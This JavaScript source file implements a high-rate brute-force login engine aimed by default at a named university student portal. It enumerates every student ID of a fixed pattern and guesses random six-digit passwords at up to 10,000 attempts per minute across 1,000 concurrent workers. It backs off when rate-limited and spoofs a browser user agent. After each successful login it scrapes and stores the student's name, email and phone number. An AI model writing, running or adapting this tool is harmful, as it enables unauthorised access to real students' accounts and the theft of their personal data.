const axios = require('axios');
const { wrapper: axiosCookieSupport } = require('axios-cookiejar-support');
const { CookieJar } = require('tough-cookie');
const fs = require('fs');
const path = require('path');
const EventEmitter = require('events');
const Database = require('./database');

const DATA_DIR = path.join(__dirname, '..', 'data');
const LOGS_DIR = path.join(__dirname, '..', 'logs');
const STATE_FILE = path.join(DATA_DIR, 'engine_state.json');

function envInt(name, fallback) {
    const v = parseInt(process.env[name], 10);
    return Number.isFinite(v) && v > 0 ? v : fallback;
}

function sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

// Every possible username: D102 + 4 digits = 10,000 combos.
// For example D1023983 (4-digit numeric, no zero padding), so 1000..9999 come first, then the rest.
function buildUsernamePool() {
    const pool = [];
    for (let i = 1000; i <= 9999; i++) {
        pool.push('D102' + i);
    }
    for (let i = 0; i < 1000; i++) {
        pool.push('D102' + String(i).padStart(4, '0'));
    }
    return pool;
}

class CredentialEngine extends EventEmitter {
    constructor() {
        super();
        this.LOGIN_URL = process.env.LOGIN_URL || 'https://unidel.waeup.org/login';
        this.LOGIN_FIELD = process.env.LOGIN_FIELD || 'form.login';
        this.PASSWORD_FIELD = process.env.PASSWORD_FIELD || 'form.password';
        this._isRunning = false;
        this.timerId = null;
        this.inFlight = 0;
        this.attemptAccumulator = 0;

        // Throughput settings: 10,000 attempts per minute with up to 1,000 in flight.
        this.targetPerMinute = envInt('TARGET_PER_MINUTE', 10000);
        this.maxConcurrency = envInt('MAX_CONCURRENCY', 1000);
        this.tickMs = 100;
        this.maxLogsInMemory = 1000;

        // Engine phase: 'username' = testing new usernames, 'password' = password-only mode.
        this.mode = 'username';

        // Back-off state when the server errors or rate-limits.
        this.backoffUntil = 0;

        // Ensure directories exist before loading persisted files.
        [DATA_DIR, LOGS_DIR].forEach(dir => {
            if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
        });

        this.usersFile = path.join(DATA_DIR, 'users.json');
        this.logsDir = LOGS_DIR;
        this.logsFile = this.getLogFile(new Date());
        this.db = new Database();

        // Load persisted state so the session survives restarts.
        const persisted = this.loadState();
        this.stats = {
            total_generated: 0,
            successful_logins: 0,
            failed_logins: 0,
            server_errors: 0,
            started_at: null,
            password_attempts: 0,
            usernames_tested: 0,
            ...(persisted.stats || {})
        };

        this.mode = persisted.mode === 'password' ? 'password' : 'username';
        this.users = this.loadUsers();
        this.logs = this.loadLogs();
        this.usernamePool = buildUsernamePool();
        this.poolIndex = 0;

        // Async append stream for attempts.
        this.logStream = fs.createWriteStream(this.logsFile, { flags: 'a' });
        this.logStream.on('error', (e) => console.error('Log stream error:', e.message));

        // One axios instance per worker, so each worker keeps its own cookie jar.
        this.workerClients = [];
        for (let i = 0; i < this.maxConcurrency; i++) {
            this.workerClients.push(axiosCookieSupport(axios.create({
                timeout: envInt('REQUEST_TIMEOUT_MS', 30000),
                maxRedirects: 5,
                jar: new CookieJar(),
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                }
            })));
        }

        // Periodically persist stats so a crash loses at most ~1 second.
        this.stateFlushId = setInterval(() => this.saveState(), 1000);
        if (this.stateFlushId.unref) this.stateFlushId.unref();

        // Emit a snapshot every second so clients get live stats.
        this.statsEmitId = setInterval(() => this.emitStats(), 1000);
        if (this.statsEmitId.unref) this.statsEmitId.unref();

        // Resume automatically if the engine was running before the restart.
        if (persisted.running) {
            console.log('↻ Engine was running before restart. Resuming automatically.');
            this.start();
        }
    }

    emitStats() {
        this.emit('stats', this.getFullStats());
    }

    emitLog(entry) {
        this.emit('log', entry);
    }

    getLogFile(date) {
        return path.join(LOGS_DIR, `attempts_${date.toISOString().split('T')[0]}.log`);
    }

    findLatestLogFile() {
        try {
            const files = fs.readdirSync(LOGS_DIR)
                .filter(f => /^attempts_.*\.log$/.test(f))
                .sort();
            if (files.length === 0) return null;
            return path.join(LOGS_DIR, files[files.length - 1]);
        } catch (e) {
            return null;
        }
    }

    loadState() {
        try {
            if (fs.existsSync(STATE_FILE)) {
                return JSON.parse(fs.readFileSync(STATE_FILE, 'utf8')) || {};
            }
        } catch (e) {
            console.error('Error loading engine state:', e.message);
        }
        return {};
    }

    saveState() {
        const payload = {
            running: this._isRunning,
            mode: this.mode,
            stats: this.stats,
            target_per_minute: this.targetPerMinute,
            max_concurrency: this.maxConcurrency,
            saved_at: new Date().toISOString()
        };
        try {
            fs.writeFileSync(STATE_FILE, JSON.stringify(payload, null, 2));
        } catch (e) {
            console.error('Error saving engine state:', e.message);
        }
    }

    generatePassword() {
        return String(Math.floor(100000 + Math.random() * 900000));
    }

    // Phase 1: get the next untested username from the pool.
    nextUsername() {
        while (this.poolIndex < this.usernamePool.length) {
            const username = this.usernamePool[this.poolIndex++];
            if (!this.db.isFailed(username)) return username;
        }
        return null;
    }

    // Phase 2: pick an active (known-good) username and a fresh password.
    generatePasswordCredential() {
        const active = this.db.getActiveUsernames();
        if (active.length === 0) return null;
        const username = active[Math.floor(Math.random() * active.length)];
        return { username, password: this.generatePassword() };
    }

    nextCredential() {
        if (this.mode === 'username') {
            const username = this.nextUsername();
            if (username) {
                return { username, password: this.generatePassword(), phase: 'username' };
            }
            // Pool exhausted: switch to password-only mode.
            this.mode = 'password';
            this.saveState();
            this.emitStats();
        }
        if (this.mode === 'password') {
            const cred = this.generatePasswordCredential();
            if (cred) return { ...cred, phase: 'password' };
        }
        return null;
    }

    loadUsers() {
        try {
            if (fs.existsSync(this.usersFile)) {
                const data = fs.readFileSync(this.usersFile, 'utf8');
                const parsed = JSON.parse(data);
                return Array.isArray(parsed) ? parsed : [];
            }
        } catch (e) {
            console.error('Error loading users:', e.message);
        }
        return [];
    }

    saveUsers() {
        try {
            fs.writeFileSync(this.usersFile, JSON.stringify(this.users, null, 2));
        } catch (e) {
            console.error('Error saving users:', e.message);
        }
    }

    loadLogs() {
        try {
            const latest = this.findLatestLogFile();
            if (!latest) return [];
            const lines = fs.readFileSync(latest, 'utf8').split('\n').filter(Boolean);
            const recent = lines.slice(-this.maxLogsInMemory);
            const logs = [];
            for (const line of recent) {
                try {
                    logs.push(JSON.parse(line));
                } catch (e) {
                    // Skip malformed line.
                }
            }
            return logs;
        } catch (e) {
            console.error('Error loading logs:', e.message);
            return [];
        }
    }

    logAttempt(credential, success, userInfo = null, error = null) {
        const logEntry = {
            timestamp: new Date().toISOString(),
            username: credential.username,
            password: credential.password,
            phase: credential.phase,
            success,
            user_info: userInfo,
            error
        };

        this.logs.push(logEntry);
        if (this.logs.length > this.maxLogsInMemory) {
            this.logs.splice(0, this.logs.length - this.maxLogsInMemory);
        }

        try {
            this.logStream.write(JSON.stringify(logEntry) + '\n');
        } catch (e) {
            console.error('Error writing log:', e.message);
        }

        this.emitLog(logEntry);
    }

    // Real login: GET the login page for a session cookie, then POST the form.
    async attemptLogin(username, password, slot = 0) {
        const client = this.workerClients[slot % this.workerClients.length];
        const loginPage = await client.get(this.LOGIN_URL);
        const form = new URLSearchParams();
        form.set(this.LOGIN_FIELD, username);
        form.set(this.PASSWORD_FIELD, password);
        form.set('camefrom', '');
        form.set('SUBMIT', 'Login');

        const response = await client.post(this.LOGIN_URL, form.toString(), {
            headers: {
                'Content-Type': 'application/x-www-form-urlencoded',
                'Referer': this.LOGIN_URL,
                'Origin': new URL(this.LOGIN_URL).origin
            }
        });

        const finalUrl = (response.request && response.request.res && response.request.res.responseUrl) || this.LOGIN_URL;
        const html = typeof response.data === 'string' ? response.data : JSON.stringify(response.data);

        if (this.isLoginSuccessful(html, finalUrl)) {
            return this.extractUserInfo(html, username);
        }
        return null;
    }

    isLoginSuccessful(html, finalUrl) {
        if (!html) return false;
        // A failed login keeps the login form on the page (even if the page has a "logout" tip).
        if (/<form[^>]*method=["']?post["']?[^>]*>/i.test(html) && /name=["']?form\.password["']?/i.test(html)) {
            return false;
        }
        // Kofa-style sites show a Logout link on logged-in pages only.
        if (/logout/i.test(html)) return true;
        if (/logged in as/i.test(html)) return true;
        const url = finalUrl || '';
        const loginPath = (new URL(this.LOGIN_URL)).pathname;
        if (url.indexOf(loginPath) === -1) return true;
        return false;
    }

    extractUserInfo(html, username) {
        if (typeof html !== 'string') return null;
        const emailMatch = html.match(/["']?email["']?\s*:\s*["']([^"']+)["']/i);
        const nameMatch = html.match(/["']?name["']?\s*:\s*["']([^"']+)["']/i);
        const phoneMatch = html.match(/["']?phone["']?\s*:\s*["']([^"']+)["']/i);

        // Fallback: the breadcrumb link /students/<id> goes to the student's name.
        const crumb = html.match(/href="[^"]*\/students\/[^"\/]+\/index"[^>]*>\s*([^<]+?)\s*<\/a>/i);

        const userInfo = {
            username,
            email: emailMatch ? emailMatch[1] : `${username}@example.com`,
            full_name: nameMatch ? nameMatch[1] : (crumb ? crumb[1] : `User ${username}`),
            phone_number: phoneMatch ? phoneMatch[1] : '',
            logged_in_at: new Date().toISOString()
        };

        return userInfo;
    }

    async processCredential(credential, slot = 0) {
        this.stats.total_generated++;
        if (credential.phase === 'password') this.stats.password_attempts++;
        else this.stats.usernames_tested++;

        const result = {
            credential,
            success: false,
            timestamp: new Date().toISOString()
        };

        try {
            const userInfo = await this.attemptLogin(credential.username, credential.password, slot);

            if (userInfo) {
                this.stats.successful_logins++;
                this.users.push(userInfo);
                this.saveUsers();
                result.success = true;
                result.user_info = userInfo;
                this.logAttempt(credential, true, userInfo);
            } else {
                this.stats.failed_logins++;
                this.db.addActive(credential.username);
                result.error = 'Login failed';
                this.logAttempt(credential, false, null, 'Login failed');
            }
        } catch (error) {
            // Server or network error: back off a little, do not mark the username as failed.
            this.stats.server_errors++;
            result.error = error.message;
            if (error.response && (error.response.status === 429 || error.response.status >= 500)) {
                this.backoffUntil = Math.max(this.backoffUntil, Date.now() + 2000);
            }
            this.logAttempt(credential, false, null, error.message);
        }

        return result;
    }

    async runOnce(slot = 0) {
        if (Date.now() < this.backoffUntil) return null;
        const credential = this.nextCredential();
        if (!credential) return null;
        return this.processCredential(credential, slot);
    }

    scheduleTick() {
        if (!this._isRunning) return;

        const perSecond = this.targetPerMinute / 60;
        const perTick = perSecond * (this.tickMs / 1000);
        this.attemptAccumulator += perTick;

        let toDispatch = Math.floor(this.attemptAccumulator);
        this.attemptAccumulator -= toDispatch;

        while (toDispatch > 0 && this.inFlight < this.maxConcurrency && this._isRunning) {
            toDispatch--;
            this.inFlight++;
            const slot = this.inFlight;

            this.runOnce(slot)
                .then((result) => {
                    if (!result) return;
                    const status = result.success ? '✓ SUCCESS' : '✗ FAILED';
                    const timestamp = result.timestamp.split('T')[1].split('.')[0];
                    if (result.success) {
                        console.log(`[${timestamp}] ${status} - ${result.credential.username} -> ${result.user_info?.email || 'N/A'}`);
                    }
                })
                .catch(() => {})
                .finally(() => {
                    this.inFlight--;
                });
        }
    }

    start() {
        if (this._isRunning) return;

        this._isRunning = true;
        if (!this.stats.started_at) {
            this.stats.started_at = new Date().toISOString();
        }

        console.log(`🚀 Engine started at ${new Date().toISOString()}`);
        console.log(`🎯 Login URL: ${this.LOGIN_URL}`);
        console.log(`⚡ Target: ${this.targetPerMinute} attempts/min, max concurrency: ${this.maxConcurrency}`);
        console.log(`🔀 Mode: ${this.mode}`);

        this.saveState();
        this.emitStats();
        this.timerId = setInterval(() => this.scheduleTick(), this.tickMs);
        this.scheduleTick();
    }

    stop() {
        if (!this._isRunning) return;

        this._isRunning = false;
        if (this.timerId) {
            clearInterval(this.timerId);
            this.timerId = null;
        }

        this.saveState();
        this.emitStats();
        console.log(`\n🛑 Engine stopped at ${new Date().toISOString()}`);
        this.printStats();
    }

    isRunning() {
        return this._isRunning;
    }

    getStats() {
        return { ...this.stats };
    }

    getFullStats() {
        return {
            ...this.getStats(),
            ...this.db.getStats(),
            mode: this.mode,
            running: this.isRunning(),
            target_per_minute: this.targetPerMinute,
            max_concurrency: this.maxConcurrency,
            in_flight: this.inFlight
        };
    }

    getUsers() {
        return [...this.users];
    }

    getLogs() {
        return [...this.logs];
    }

    printStats() {
        const dbStats = this.db.getStats();
        console.log('\n' + '='.repeat(50));
        console.log('CREDENTIAL ENGINE STATISTICS');
        console.log('='.repeat(50));
        console.log(`Total Generated:    ${this.stats.total_generated}`);
        console.log(`Password Attempts:  ${this.stats.password_attempts}`);
        console.log(`Successful Logins:  ${this.stats.successful_logins}`);
        console.log(`Failed Logins:      ${this.stats.failed_logins}`);
        console.log(`Server Errors:      ${this.stats.server_errors}`);
        console.log(`Total in DB:        ${dbStats.total_failed}`);
        console.log(`Active Usernames:   ${dbStats.active_usernames}`);
        console.log(`Users Saved:        ${this.users.length}`);
        console.log(`Mode:               ${this.mode}`);
        console.log('='.repeat(50));
    }

    cleanup() {
        if (this._isRunning) this.stop();
        clearInterval(this.stateFlushId);
        clearInterval(this.statsEmitId);
        this.saveState();
        this.db.close();
        if (this.logStream) this.logStream.end();
    }
}

module.exports = CredentialEngine;